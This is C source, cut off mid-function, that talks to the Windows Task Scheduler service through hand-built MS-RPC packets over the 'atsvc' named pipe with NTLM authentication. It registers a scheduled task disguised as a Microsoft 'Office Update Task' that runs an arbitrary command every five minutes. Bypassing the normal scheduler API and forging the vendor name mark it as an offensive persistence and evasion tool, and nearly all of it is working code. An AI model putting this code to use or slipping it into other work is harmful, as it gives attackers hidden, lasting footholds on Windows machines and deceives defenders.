#define _CRT_SECURE_NO_WARNINGS
#define SECURITY_WIN32
#include <windows.h>
#include <security.h>
#include <stdio.h>
#include <string.h>

#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "secur32.lib")


#define TSCH_OPNUM_REGISTER_TASK   1
#define TSCH_OPNUM_DELETE          13

#define TSCH_PIPE_NAME    "atsvc"
#define TSCH_IF_UUID      "86d35949-83c9-4044-b424-db363231fd0c"
#define TSCH_IF_VERSION   1

#define MAX_RPC_PACKET_LENGTH      32768
#define MAX_PROCEDURE_DATA_LENGTH  24576

#define RPC_AUTH_TYPE_NTLM         0x0A
#define RPC_AUTH_LEVEL_PKT_PRIVACY 0x06

#define CALC_ALIGN_PADDING(VALUE_LENGTH, ALIGN_BYTES) \
    ((((VALUE_LENGTH + (ALIGN_BYTES) - 1) / (ALIGN_BYTES)) * (ALIGN_BYTES)) - (VALUE_LENGTH))


struct RpcBaseHeaderStruct
{
    WORD  wVersion;
    BYTE  bPacketType;
    BYTE  bPacketFlags;
    DWORD dwDataRepresentation;
    WORD  wFragLength;
    WORD  wAuthLength;
    DWORD dwCallIndex;
};

struct RpcRequestHeaderStruct
{
    DWORD dwAllocHint;
    WORD  wContextID;
    WORD  wProcedureNumber;
};

struct RpcResponseHeaderStruct
{
    DWORD dwAllocHint;
    WORD  wContextID;
    BYTE  bCancelCount;
    BYTE  bAlign[1];
};

struct RpcBindRequestContextEntryStruct
{
    WORD  wContextID;
    WORD  wTransItemCount;
    BYTE  bInterfaceUUID[16];
    DWORD dwInterfaceVersion;
    BYTE  bTransferSyntaxUUID[16];
    DWORD dwTransferSyntaxVersion;
};

struct RpcBindRequestHeaderStruct
{
    WORD  wMaxSendFrag;
    WORD  wMaxRecvFrag;
    DWORD dwAssocGroup;
    BYTE  bContextCount;
    BYTE  bAlign[3];
    struct RpcBindRequestContextEntryStruct Context;
};

struct RpcAuthVerifierStruct
{
    BYTE  bAuthType;
    BYTE  bAuthLevel;
    BYTE  bAuthPadLength;
    BYTE  bAuthReserved;
    DWORD dwAuthContextId;
};

struct RpcConnectionStruct
{
    HANDLE     hFile;
    DWORD      dwCallIndex;
    DWORD      dwInputError;
    DWORD      dwRequestInitialised;
    BYTE       bProcedureInputData[MAX_PROCEDURE_DATA_LENGTH];
    DWORD      dwProcedureInputDataLength;
    BYTE       bProcedureOutputData[MAX_PROCEDURE_DATA_LENGTH];
    DWORD      dwProcedureOutputDataLength;

    CredHandle hCred;
    CtxtHandle hCtx;
    BOOL       bAuthenticated;
    DWORD      dwMaxSignature;
    DWORD      dwSecurityTrailer;
    DWORD      dwAssocGroup;
    DWORD      dwAuthSequence;
};


static const wchar_t* xml =
L"<?xml version=\"1.0\" encoding=\"UTF-16\"?>\n"
L"<Task version=\"1.3\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">\n"
L"  <RegistrationInfo>\n"
L"    <Author>Microsoft Corporation</Author>\n"
L"    <Description>Office Update Task.</Description>\n"
L"    <URI>\\Microsoft Corporation</URI>\n"
L"  </RegistrationInfo>\n"
L"  <Triggers>\n"
L"    <TimeTrigger id=\"Trigger1\">\n"
L"      <Repetition>\n"
L"        <Interval>PT5M</Interval>\n"
L"        <StopAtDurationEnd>false</StopAtDurationEnd>\n"
L"      </Repetition>\n"
L"      <StartBoundary>2005-01-01T12:05:00</StartBoundary>\n"
L"      <Enabled>true</Enabled>\n"
L"    </TimeTrigger>\n"
L"  </Triggers>\n"
L"  <Principals>\n"
L"    <Principal id=\"Author\">\n"
L"      <UserId>%s</UserId>\n"
L"      <LogonType>InteractiveToken</LogonType>\n"
L"      <RunLevel>LeastPrivilege</RunLevel>\n"
L"    </Principal>\n"
L"  </Principals>\n"
L"  <Settings>\n"
L"    <MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>\n"
L"    <DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>\n"
L"    <StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>\n"
L"    <AllowHardTerminate>true</AllowHardTerminate>\n"
L"    <StartWhenAvailable>false</StartWhenAvailable>\n"
L"    <RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>\n"
L"    <IdleSettings>\n"
L"      <Duration>PT10M</Duration>\n"
L"      <WaitTimeout>PT1H</WaitTimeout>\n"
L"      <StopOnIdleEnd>false</StopOnIdleEnd>\n"
L"      <RestartOnIdle>false</RestartOnIdle>\n"
L"    </IdleSettings>\n"
L"    <AllowStartOnDemand>true</AllowStartOnDemand>\n"
L"    <Enabled>true</Enabled>\n"
L"    <Hidden>false</Hidden>\n"
L"    <RunOnlyIfIdle>false</RunOnlyIfIdle>\n"
L"    <WakeToRun>false</WakeToRun>\n"
L"    <ExecutionTimeLimit>PT5H</ExecutionTimeLimit>\n"
L"    <Priority>7</Priority>\n"
L"  </Settings>\n"
L"  <Actions Context=\"Author\">\n"
L"    <Exec>\n"
L"      <Command>%s</Command>\n"
L"    </Exec>\n"
L"  </Actions>\n"
L"</Task>\n";


DWORD RpcConvertUUID(const char* pString, BYTE* pUUID, DWORD dwMaxLength)
{
    BYTE bUUID[16], bFixed[16];
    DWORD len, processed = 0;
    BYTE ch, val, cur = 0;

    if (dwMaxLength < 16) return 1;
    len = (DWORD)strlen(pString);
    if (len != 36) return 1;

    for (DWORD i = 0; i < len; i++) {
        ch = (BYTE)pString[i];
        if (i == 8 || i == 13 || i == 18 || i == 23) {
            if (ch != '-') return 1;
            continue;
        }
        if (ch >= 'a' && ch <= 'f')      val = 10 + (ch - 'a');
        else if (ch >= 'A' && ch <= 'F') val = 10 + (ch - 'A');
        else if (ch >= '0' && ch <= '9') val = ch - '0';
        else return 1;

        if ((processed % 2) == 0) cur = val << 4;
        else { cur |= val; bUUID[(processed - 1) / 2] = cur; }
        processed++;
    }

    memcpy(bFixed, bUUID, 16);
    bFixed[0] = bUUID[3]; bFixed[1] = bUUID[2];
    bFixed[2] = bUUID[1]; bFixed[3] = bUUID[0];
    bFixed[4] = bUUID[5]; bFixed[5] = bUUID[4];
    bFixed[6] = bUUID[7]; bFixed[7] = bUUID[6];
    memcpy(pUUID, bFixed, 16);
    return 0;
}

static DWORD AppendAuthTrailer(BYTE* sendBuf, DWORD pos, BYTE authPadLen,
                               void* pAuthBlob, DWORD authBlobLen)
{
    struct RpcAuthVerifierStruct ver;
    memset(&ver, 0, sizeof(ver));
    ver.bAuthType      = RPC_AUTH_TYPE_NTLM;
    ver.bAuthLevel     = RPC_AUTH_LEVEL_PKT_PRIVACY;
    ver.bAuthPadLength = authPadLen;
    ver.dwAuthContextId = 0;

    memcpy(sendBuf + pos, &ver, sizeof(ver)); pos += sizeof(ver);
    memcpy(sendBuf + pos, pAuthBlob, authBlobLen); pos += authBlobLen;
    return pos;
}

static DWORD BuildBindBody(BYTE* sendBuf, DWORD pos,
                           DWORD assocGroup,
                           const char* ifUUID, DWORD ifVersion)
{
    struct RpcBindRequestHeaderStruct body;
    memset(&body, 0, sizeof(body));
    body.wMaxSendFrag = MAX_RPC_PACKET_LENGTH;
    body.wMaxRecvFrag = MAX_RPC_PACKET_LENGTH;
    body.dwAssocGroup = assocGroup;
    body.bContextCount = 1;
    body.Context.wContextID = 0;
    body.Context.wTransItemCount = 1;
    body.Context.dwInterfaceVersion = ifVersion;
    body.Context.dwTransferSyntaxVersion = 2;

    RpcConvertUUID(ifUUID, body.Context.bInterfaceUUID, 16);
    RpcConvertUUID("8a885d04-1ceb-11c9-9fe8-08002b104860",
                   body.Context.bTransferSyntaxUUID, 16);

    memcpy(sendBuf + pos, &body, sizeof(body));
    return pos + sizeof(body);
}

static DWORD ParseBindAckAuth(BYTE* recvBuf, DWORD recvLen,
                               DWORD* pAssocGroup,
                               BYTE** ppAuthBlob, DWORD* pAuthBlobLen)
{
    struct RpcBaseHeaderStruct* pHdr = (struct RpcBaseHeaderStruct*)recvBuf;

    if (recvLen < sizeof(struct RpcBaseHeaderStruct) + 8) return 1;

    BYTE* pBody = recvBuf + sizeof(struct RpcBaseHeaderStruct);
    if (pAssocGroup) {
        *pAssocGroup = *(DWORD*)(pBody + 4);
    }

    if (pHdr->wAuthLength > 0 && ppAuthBlob && pAuthBlobLen) {
        *pAuthBlobLen = pHdr->wAuthLength;
        *ppAuthBlob   = recvBuf + pHdr->wFragLength - pHdr->wAuthLength;
    }
    else if (ppAuthBlob) {
        *ppAuthBlob   = NULL;
        *pAuthBlobLen = 0;
    }

    return 0;
}

DWORD RpcBind(struct RpcConnectionStruct* pConn, const char* pInterfaceUUID, DWORD dwInterfaceVersion)
{
    SECURITY_STATUS ss;
    TimeStamp       tsExpiry;
    ULONG           ulAttrs = 0;
    DWORD           dwBytesWritten = 0, dwBytesRead = 0;
    BYTE            sendBuf[MAX_RPC_PACKET_LENGTH];
    BYTE            recvBuf[MAX_RPC_PACKET_LENGTH];
    DWORD           pos;

    ss = AcquireCredentialsHandleW(
        NULL, (SEC_WCHAR*)L"NTLM", SECPKG_CRED_OUTBOUND,
        NULL, NULL, NULL, NULL, &pConn->hCred, &tsExpiry);
    if (ss != SEC_E_OK) {
        printf("[Auth] AcquireCredentialsHandle: 0x%08lX\n", ss);
        return 1;
    }

    DWORD dwISCFlags = ISC_REQ_ALLOCATE_MEMORY | ISC_REQ_CONFIDENTIALITY |
        ISC_REQ_INTEGRITY | ISC_REQ_REPLAY_DETECT | ISC_REQ_SEQUENCE_DETECT |
        ISC_REQ_USE_DCE_STYLE;

    SecBuffer     outBuf1  = { 0, SECBUFFER_TOKEN, NULL };
    SecBufferDesc outDesc1 = { SECBUFFER_VERSION, 1, &outBuf1 };

    ss = InitializeSecurityContextW(
        &pConn->hCred, NULL, NULL,
        dwISCFlags,
        0, SECURITY_NATIVE_DREP, NULL, 0,
        &pConn->hCtx, &outDesc1, &ulAttrs, &tsExpiry);
    if (ss != SEC_I_CONTINUE_NEEDED) {
        printf("[Auth] ISC #1: 0x%08lX\n", ss);
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }

    pos = sizeof(struct RpcBaseHeaderStruct);
    pos = BuildBindBody(sendBuf, pos, 0, pInterfaceUUID, dwInterfaceVersion);

    pos = AppendAuthTrailer(sendBuf, pos, 0, outBuf1.pvBuffer, outBuf1.cbBuffer);

    struct RpcBaseHeaderStruct* pSendHdr = (struct RpcBaseHeaderStruct*)sendBuf;
    memset(pSendHdr, 0, sizeof(*pSendHdr));
    pSendHdr->wVersion             = 5;
    pSendHdr->bPacketType          = 11;
    pSendHdr->bPacketFlags         = 3;
    pSendHdr->dwDataRepresentation = 0x10;
    pSendHdr->dwCallIndex          = pConn->dwCallIndex;
    pSendHdr->wAuthLength          = (WORD)outBuf1.cbBuffer;
    pSendHdr->wFragLength          = (WORD)pos;

    FreeContextBuffer(outBuf1.pvBuffer);

    if (!WriteFile(pConn->hFile, sendBuf, pos, &dwBytesWritten, NULL)) {
        printf("[Auth] WriteFile bind: %lu\n", GetLastError());
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }
    pConn->dwCallIndex++;

    memset(recvBuf, 0, sizeof(recvBuf));
    if (!ReadFile(pConn->hFile, recvBuf, sizeof(recvBuf), &dwBytesRead, NULL)) {
        printf("[Auth] ReadFile bind_ack: %lu\n", GetLastError());
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }

    struct RpcBaseHeaderStruct* pAckHdr = (struct RpcBaseHeaderStruct*)recvBuf;
    if (pAckHdr->wVersion != 5 || pAckHdr->bPacketType != 12) {
        printf("[Auth] Bad bind_ack: ver=%u type=%u\n",
            pAckHdr->wVersion, pAckHdr->bPacketType);
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }

    BYTE*  pType2    = NULL;
    DWORD  type2Len  = 0;
    DWORD  assocGrp  = 0;
    ParseBindAckAuth(recvBuf, dwBytesRead, &assocGrp, &pType2, &type2Len);
    pConn->dwAssocGroup = assocGrp;

    if (pType2 == NULL || type2Len == 0) {
        printf("[Auth] bind_ack has no auth data\n");
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }

    SecBuffer     inBuf2   = { type2Len, SECBUFFER_TOKEN, pType2 };
    SecBufferDesc inDesc2  = { SECBUFFER_VERSION, 1, &inBuf2 };
    SecBuffer     outBuf3  = { 0, SECBUFFER_TOKEN, NULL };
    SecBufferDesc outDesc3 = { SECBUFFER_VERSION, 1, &outBuf3 };

    ss = InitializeSecurityContextW(
        &pConn->hCred, &pConn->hCtx, NULL,
        dwISCFlags,
        0, SECURITY_NATIVE_DREP, &inDesc2, 0,
        &pConn->hCtx, &outDesc3, &ulAttrs, &tsExpiry);
    BOOL needFinalIsc = (ss == SEC_I_CONTINUE_NEEDED);
    if (ss != SEC_I_CONTINUE_NEEDED && ss != SEC_E_OK) {
        printf("[Auth] ISC #2: 0x%08lX\n", ss);
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }

    memset(sendBuf, 0, sizeof(sendBuf));
    pos = sizeof(struct RpcBaseHeaderStruct);
    pos = BuildBindBody(sendBuf, pos, pConn->dwAssocGroup, pInterfaceUUID, dwInterfaceVersion);
    pos = AppendAuthTrailer(sendBuf, pos, 0, outBuf3.pvBuffer, outBuf3.cbBuffer);

    pSendHdr = (struct RpcBaseHeaderStruct*)sendBuf;
    memset(pSendHdr, 0, sizeof(*pSendHdr));
    pSendHdr->wVersion             = 5;
    pSendHdr->bPacketType          = 14;
    pSendHdr->bPacketFlags         = 3;
    pSendHdr->dwDataRepresentation = 0x10;
    pSendHdr->dwCallIndex          = pConn->dwCallIndex;
    pSendHdr->wAuthLength          = (WORD)outBuf3.cbBuffer;
    pSendHdr->wFragLength          = (WORD)pos;

    FreeContextBuffer(outBuf3.pvBuffer);

    if (!WriteFile(pConn->hFile, sendBuf, pos, &dwBytesWritten, NULL)) {
        printf("[Auth] WriteFile alter_context: %lu\n", GetLastError());
        DeleteSecurityContext(&pConn->hCtx);
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }
    pConn->dwCallIndex++;

    memset(recvBuf, 0, sizeof(recvBuf));
    if (!ReadFile(pConn->hFile, recvBuf, sizeof(recvBuf), &dwBytesRead, NULL)) {
        printf("[Auth] ReadFile alter_context_resp: %lu\n", GetLastError());
        DeleteSecurityContext(&pConn->hCtx);
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }

    struct RpcBaseHeaderStruct* pAltRespHdr = (struct RpcBaseHeaderStruct*)recvBuf;
    if (pAltRespHdr->wVersion != 5 || pAltRespHdr->bPacketType != 15) {
        printf("[Auth] Bad alter_context_resp: ver=%u type=%u\n",
            pAltRespHdr->wVersion, pAltRespHdr->bPacketType);
        DeleteSecurityContext(&pConn->hCtx);
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }

    if (needFinalIsc) {
        BYTE*  pFinalToken  = NULL;
        DWORD  finalTokenLen = 0;
        if (pAltRespHdr->wAuthLength > 0) {
            finalTokenLen = pAltRespHdr->wAuthLength;
            pFinalToken   = recvBuf + pAltRespHdr->wFragLength - finalTokenLen;
        }

        SecBuffer     inBuf3   = { finalTokenLen, SECBUFFER_TOKEN, pFinalToken };
        SecBufferDesc inDesc3  = { SECBUFFER_VERSION, 1, &inBuf3 };
        SecBuffer     outBuf4  = { 0, SECBUFFER_TOKEN, NULL };
        SecBufferDesc outDesc4 = { SECBUFFER_VERSION, 1, &outBuf4 };

        ss = InitializeSecurityContextW(
            &pConn->hCred, &pConn->hCtx, NULL,
            dwISCFlags,
            0, SECURITY_NATIVE_DREP, &inDesc3, 0,
            &pConn->hCtx, &outDesc4, &ulAttrs, &tsExpiry);
        if (ss != SEC_E_OK) {
            printf("[Auth] ISC #3: 0x%08lX\n", ss);
            DeleteSecurityContext(&pConn->hCtx);
            FreeCredentialsHandle(&pConn->hCred);
            return 1;
        }
        if (outBuf4.pvBuffer) FreeContextBuffer(outBuf4.pvBuffer);
    }

    SecPkgContext_Sizes sizes;
    ss = QueryContextAttributes(&pConn->hCtx, SECPKG_ATTR_SIZES, &sizes);
    if (ss != SEC_E_OK) {
        printf("[Auth] QueryContextAttributes: 0x%08lX\n", ss);
        DeleteSecurityContext(&pConn->hCtx);
        FreeCredentialsHandle(&pConn->hCred);
        return 1;
    }
    pConn->dwMaxSignature    = sizes.cbMaxSignature;
    pConn->dwSecurityTrailer = sizes.cbSecurityTrailer;
    pConn->bAuthenticated    = TRUE;

    printf("[Auth] NTLM auth OK (sig=%lu, trailer=%lu)\n",
        pConn->dwMaxSignature, pConn->dwSecurityTrailer);

    return 0;
}

DWORD RpcConnect(const char* pPipeName, const char* pInterfaceUUID,
                 DWORD dwInterfaceVersion, struct RpcConnectionStruct* pConn)
{
    // \\\\.\\pipe\\%s
    // \\\\localhost\\pipe\\%s
    // \\\\\127.0.0.1\\pipe\\%s
    // \\\\[::1]\\pipe\\%s
    char szPipePath[512];
    _snprintf(szPipePath, sizeof(szPipePath) - 1, "\\\\localhost\\pipe\\%s", pPipeName);

    HANDLE hFile = CreateFileA(szPipePath, GENERIC_READ | GENERIC_WRITE,
                               0, NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        printf("[RPC] CreateFile pipe: %lu\n", GetLastError());
        return 1;
    }

    DWORD dwMode = PIPE_READMODE_MESSAGE;
    SetNamedPipeHandleState(hFile, &dwMode, NULL, NULL);

    memset(pConn, 0, sizeof(*pConn));
    pConn->hFile       = hFile;
    pConn->dwCallIndex = 1;

    if (RpcBind(pConn, pInterfaceUUID, dwInterfaceVersion) != 0) {
        CloseHandle(hFile);
        return 1;
    }

    return 0;
}

DWORD RpcSendRequest(struct RpcConnectionStruct* pConn, DWORD dwProcedureNumber)
{
    DWORD dwBytesWritten = 0, dwBytesRead = 0;

    if (pConn->dwRequestInitialised == 0) return 1;
    pConn->dwRequestInitialised = 0;
    if (pConn->dwInputError != 0) return 1;

    DWORD stubLen = pConn->dwProcedureInputDataLength;

    DWORD authPad = CALC_ALIGN_PADDING(stubLen, 4);
    DWORD dataToEncrypt = stubLen + authPad;

    memset(&pConn->bProcedureInputData[stubLen], 0, authPad);

    BYTE sendBuf[MAX_RPC_PACKET_LENGTH];
    DWORD pos = 0;
    DWORD sigLen = pConn->dwMaxSignature;

    struct RpcBaseHeaderStruct baseHdr;
    memset(&baseHdr, 0, sizeof(baseHdr));
    baseHdr.wVersion             = 5;
    baseHdr.bPacketType          = 0;
    baseHdr.bPacketFlags         = 3;
    baseHdr.dwDataRepresentation = 0x10;
    baseHdr.dwCallIndex          = pConn->dwCallIndex;
    baseHdr.wAuthLength          = (WORD)sigLen;
    baseHdr.wFragLength          = (WORD)(sizeof(baseHdr) + sizeof(struct RpcRequestHeaderStruct) +
                                         dataToEncrypt +
                                         sizeof(struct RpcAuthVerifierStruct) + sigLen);

    struct RpcRequestHeaderStruct reqHdr;
    memset(&reqHdr, 0, sizeof(reqHdr));
    reqHdr.dwAllocHint = stubLen;
    reqHdr.wProcedureNumber = (WORD)dwProcedureNumber;

    memcpy(sendBuf + pos, &baseHdr, sizeof(baseHdr)); pos += sizeof(baseHdr);
    memcpy(sendBuf + pos, &reqHdr, sizeof(reqHdr));   pos += sizeof(reqHdr);

    DWORD stubOffset = pos;
    memcpy(sendBuf + pos, pConn->bProcedureInputData, dataToEncrypt); pos += dataToEncrypt;

    DWORD trailerOffset = pos;
    struct RpcAuthVerifierStruct ver;
    memset(&ver, 0, sizeof(ver));
    ver.bAuthType       = RPC_AUTH_TYPE_NTLM;
    ver.bAuthLevel      = RPC_AUTH_LEVEL_PKT_PRIVACY;
    ver.bAuthPadLength  = (BYTE)authPad;
    ver.dwAuthContextId = 0;
    memcpy(sendBuf + pos, &ver, sizeof(ver)); pos += sizeof(ver);

    DWORD authOffset = pos;
    memset(sendBuf + pos, 0, sigLen); pos += sigLen;

    SecBuffer encBufs[4];
    encBufs[0].BufferType = SECBUFFER_DATA | SECBUFFER_READONLY_WITH_CHECKSUM;
    encBufs[0].cbBuffer   = stubOffset;
    encBufs[0].pvBuffer   = sendBuf;
    encBufs[1].BufferType = SECBUFFER_DATA;
    encBufs[1].cbBuffer   = dataToEncrypt;
    encBufs[1].pvBuffer   = sendBuf + stubOffset;
    encBufs[2].BufferType = SECBUFFER_DATA | SECBUFFER_READONLY_WITH_CHECKSUM;
    encBufs[2].cbBuffer   = sizeof(struct RpcAuthVerifierStruct);
    encBufs[2].pvBuffer   = sendBuf + trailerOffset;
    encBufs[3].BufferType = SECBUFFER_TOKEN;
    encBufs[3].cbBuffer   = sigLen;
    encBufs[3].pvBuffer   = sendBuf + authOffset;

    SecBufferDesc encDesc = { SECBUFFER_VERSION, 4, encBufs };
    SECURITY_STATUS ss = EncryptMessage(&pConn->hCtx, 0, &encDesc, pConn->dwAuthSequence);
    if (ss != SEC_E_OK) {
        printf("[Auth] EncryptMessage: 0x%08lX\n", ss);
        return 1;
    }
    if (encBufs[3].cbBuffer != sigLen) {
        printf("[Auth] Unexpected signature length: %lu\n", encBufs[3].cbBuffer);
        return 1;
    }

    if (!WriteFile(pConn->hFile, sendBuf, pos, &dwBytesWritten, NULL)) {
        printf("[RPC] WriteFile request: %lu\n", GetLastError());
        return 1;
    }
    pConn->dwCallIndex++;
    pConn->dwAuthSequence++;

    BYTE recvBuf[MAX_RPC_PACKET_LENGTH];
    memset(recvBuf, 0, sizeof(recvBuf));
    if (!ReadFile(pConn->hFile, recvBuf, sizeof(recvBuf), &dwBytesRead, NULL)) {
        printf("[RPC] ReadFile response: %lu\n", GetLastError());
        return 1;
    }

    struct RpcBaseHeaderStruct* pResp = (struct RpcBaseHeaderStruct*)recvBuf;
    if (pResp->wVersion != 5) {
        printf("[RPC] Bad response version: %u\n", pResp->wVersion);
        return 1;
    }

    if (pResp->bPacketType == 3) {
        DWORD fault = 0;
        if (dwBytesRead >= sizeof(struct RpcBaseHeaderStruct) + 12)
            fault = *(DWORD*)(recvBuf + sizeof(struct RpcBaseHeaderStruct) + 8);
        printf("[RPC] Fault: 0x%08lX\n", fault);
        return 2;
    }

    if (pResp->bPacketType != 2) {
        printf("[RPC] Unexpected type: %u\n", pResp->bPacketType);
        return 1;
    }

    WORD respAuthLen = pResp->wAuthLength;
    if (respAuthLen == 0) {
        printf("[RPC] No auth in response\n");
        return 1;
    }

    BYTE* pSig     = recvBuf + pResp->wFragLength - respAuthLen;
    BYTE* pTrailer = pSig - sizeof(struct RpcAuthVerifierStruct);
    struct RpcAuthVerifierStruct* pRespVer = (struct RpcAuthVerifierStruct*)pTrailer;
    BYTE  respPad  = pRespVer->bAuthPadLength;

    DWORD headLen   = sizeof(struct RpcBaseHeaderStruct) + sizeof(struct RpcResponseHeaderStruct);
    BYTE* pEncStub  = recvBuf + headLen;
    DWORD encBlobLen = (DWORD)(pTrailer - pEncStub);

    SecBuffer decBufs[4];
    decBufs[0].BufferType = SECBUFFER_DATA | SECBUFFER_READONLY_WITH_CHECKSUM;
    decBufs[0].cbBuffer   = headLen;
    decBufs[0].pvBuffer   = recvBuf;
    decBufs[1].BufferType = SECBUFFER_DATA;
    decBufs[1].cbBuffer   = encBlobLen;
    decBufs[1].pvBuffer   = pEncStub;
    decBufs[2].BufferType = SECBUFFER_DATA | SECBUFFER_READONLY_WITH_CHECKSUM;
    decBufs[2].cbBuffer   = sizeof(struct RpcAuthVerifierStruct);
    decBufs[2].pvBuffer   = pTrailer;
    decBufs[3].BufferType = SECBUFFER_TOKEN;
    decBufs[3].cbBuffer   = respAuthLen;
    decBufs[3].pvBuffer   = pSig;

    SecBufferDesc decDesc = { SECBUFFER_VERSION, 4, decBufs };
    ULONG qop = 0;
    ss = DecryptMessage(&pConn->hCtx, &decDesc, pConn->dwAuthSequence, &qop);
    if (ss != SEC_E_OK) {
        printf("[Auth] DecryptMessage: 0x%08lX\n", ss);
        return 1;
    }
    pConn->dwAuthSequence++;

    DWORD actualStubLen = encBlobLen - respPad;

    if (actualStubLen > sizeof(pConn->bProcedureOutputData)) return 1;
    memcpy(pConn->bProcedureOutputData, pEncStub, actualStubLen);
    pConn->dwProcedureOutputDataLength = actualStubLen;

    return 0;
}

DWORD RpcInitialiseRequestData(struct RpcConnectionStruct* pConn)
{
    memset(pConn->bProcedureInputData, 0, sizeof(pConn->bProcedureInputData));
    pConn->dwProcedureInputDataLength = 0;
    memset(pConn->bProcedureOutputData, 0, sizeof(pConn->bProcedureOutputData));
    pConn->dwProcedureOutputDataLength = 0;
    pConn->dwInputError = 0;
    pConn->dwRequestInitialised = 1;
    return 0;
}

DWORD RpcAppendRequestData_Binary(struct RpcConnectionStruct* pConn, BYTE* pData, DWORD dwDataLength)
{
    DWORD avail = sizeof(pConn->bProcedureInputData) - pConn->dwProcedureInputDataLength;
    if (pConn->dwRequestInitialised == 0 || dwDataLength > avail) {
        pConn->dwInputError = 1;
        return 1;
    }
    memcpy(&pConn->bProcedureInputData[pConn->dwProcedureInputDataLength], pData, dwDataLength);
    pConn->dwProcedureInputDataLength += dwDataLength;
    pConn->dwProcedureInputDataLength += CALC_ALIGN_PADDING(dwDataLength, 4);
    return 0;
}

DWORD RpcAppendRequestData_Dword(struct RpcConnectionStruct* pConn, DWORD dwValue)
{
    return RpcAppendRequestData_Binary(pConn, (BYTE*)&dwValue, sizeof(DWORD));
}

DWORD RpcDisconnect(struct RpcConnectionStruct* pConn)
{
    if (pConn->bAuthenticated) {
        DeleteSecurityContext(&pConn->hCtx);
        FreeCredentialsHandle(&pConn->hCred);
        pConn->bAuthenticated = FALSE;
    }
    CloseHandle(pConn->hFile);
    return 0;
}


DWORD RpcAppendRequestData_WideStringData(struct RpcConnectionStruct* pConn, const wchar_t* wstr)
{
    DWORD charCount = (DWORD)wcslen(wstr) + 1;
    DWORD dataBytes = charCount * sizeof(wchar_t);

    RpcAppendRequestData_Dword(pConn, charCount);
    RpcAppendRequestData_Dword(pConn, 0);
    RpcAppendRequestData_Dword(pConn, charCount);
    RpcAppendRequestData_Binary(pConn, (BYTE*)wstr, dataBytes);
    return pConn->dwInputError ? 1 : 0;
}

DWORD RpcAppendRequestData_UniqueWideString(struct RpcConnectionStruct* pConn, const wchar_t* wstr)
{
    if (wstr != NULL) {
        RpcAppendRequestData_Dword(pConn, 1);
        return RpcAppendRequestData_WideStringData(pConn, wstr);
    }
    RpcAppendRequestData_Dword(pConn, 0);
    return pConn->dwInputError ? 1 : 0;
}

DWORD RpcAppendRequestData_RefWideString(struct RpcConnectionStruct* pConn, const wchar_t* wstr)
{
    return RpcAppendRequestData_WideStringData(pConn, wstr);
}


DWORD SchRpc_RegisterTask(
    struct RpcConnectionStruct* pConn,
    const wchar_t* path,
    const wchar_t* xmlDef,
    DWORD flags, const wchar_t* sddl,
    DWORD logonType, DWORD cCreds)
{
    DWORD st;
    RpcInitialiseRequestData(pConn);

    RpcAppendRequestData_UniqueWideString(pConn, path);
    RpcAppendRequestData_RefWideString(pConn, xmlDef);
    RpcAppendRequestData_Dword(pConn, flags);
    RpcAppendRequestData_UniqueWideString(pConn, sddl);
    RpcAppendRequestData_Dword(pConn, logonType);
    RpcAppendRequestData_Dword(pConn, cCreds);
    RpcAppendRequestData_Dword(pConn, 0);

    st = RpcSendRequest(pConn, TSCH_OPNUM_REGISTER_TASK);
    if (st != 0) {
        printf("[SchRpc] RpcSendRequest: %lu\n", st);
        return 0xFFFFFFFF;
    }

    if (pConn->dwProcedureOutputDataLength < 12)
        return ERROR_INVALID_DATA;

    return *(DWORD*)(pConn->bProcedureOutputData + pConn->dwProcedureOutputDataLength - 4);
}

DWORD SchRpc_Delete(
    struct RpcConnectionStruct* pConn,
    const wchar_t* path, DWORD flags)
{
    DWORD st;
    RpcInitialiseRequestData(pConn);

    RpcAppendRequestData_RefWideString(pConn, path);
    RpcAppendRequestData_Dword(pConn, flags);

    st = RpcSendRequest(pConn, TSCH_OPNUM_DELETE);
    if (st != 0) {
        printf("[SchRpc] RpcSendRequest: %lu\n", st);
        return 0xFFFFFFFF;
    }

    if (pConn->dwProcedureOutputDataLength < 4)
        return ERROR_INVALID_DATA;

    return *(DWORD*)(pConn->bProcedureOutputData + pConn->dwProcedureOutputDataLength - 4);
}


WCHAR* GetSID() {
    WCHAR userName[260] = { 0 };
    char sid[260] = "";
    DWORD nameSize = sizeof(userName) / sizeof(WCHAR);

    if (!GetUserNameW(userName, &nameSize)) return NULL;

    BYTE userSID[260] = { 0 };
    WCHAR userDomain[260] = { 0 };
    DWORD sidSize = sizeof(userSID);
    DWORD domainSize = sizeof(userDomain) / sizeof(WCHAR);
    SID_NAME_USE snu;

    if (!LookupAccountNameW(NULL, userName, (PSID)userSID, &sidSize,
                            userDomain, &domainSize, &snu))
        return NULL;

    PSID_IDENTIFIER_AUTHORITY psia = GetSidIdentifierAuthority((PSID)userSID);
    int sidLen = sprintf(sid, "S-%lu-", SID_REVISION);
    sidLen += sprintf(sid + sidLen, "%-lu", psia->Value[5]);

    int subAuth = *GetSidSubAuthorityCount((PSID)userSID);
    for (int i = 0; i < subAuth; i++)
        sidLen += sprintf(sid + sidLen, "-%lu", *GetSidSubAuthority((PSID)userSID, i));

    int wl = MultiByteToWideChar(CP_ACP, 0, sid, -1, NULL, 0);
    if (wl == 0) return NULL;

    WCHAR* ret = (WCHAR*)malloc(wl * sizeof(WCHAR));
    if (!ret) return NULL;

    if (MultiByteToWideChar(CP_ACP, 0, sid, -1, ret, wl) == 0) { free(ret); return NULL; }
    return ret;
}


BOOL CreateTask(const wchar_t* command) {
    struct RpcConnectionStruct conn;
    wchar_t xmlBuffer[1024 * 5] = { 0 };
    DWORD st;

    WCHAR* SID = GetSID();
    if (!SID) { printf("Fail to GetSID\n"); return FALSE; }

    swprintf(xmlBuffer, 5 * 1024, xml, SID, command);
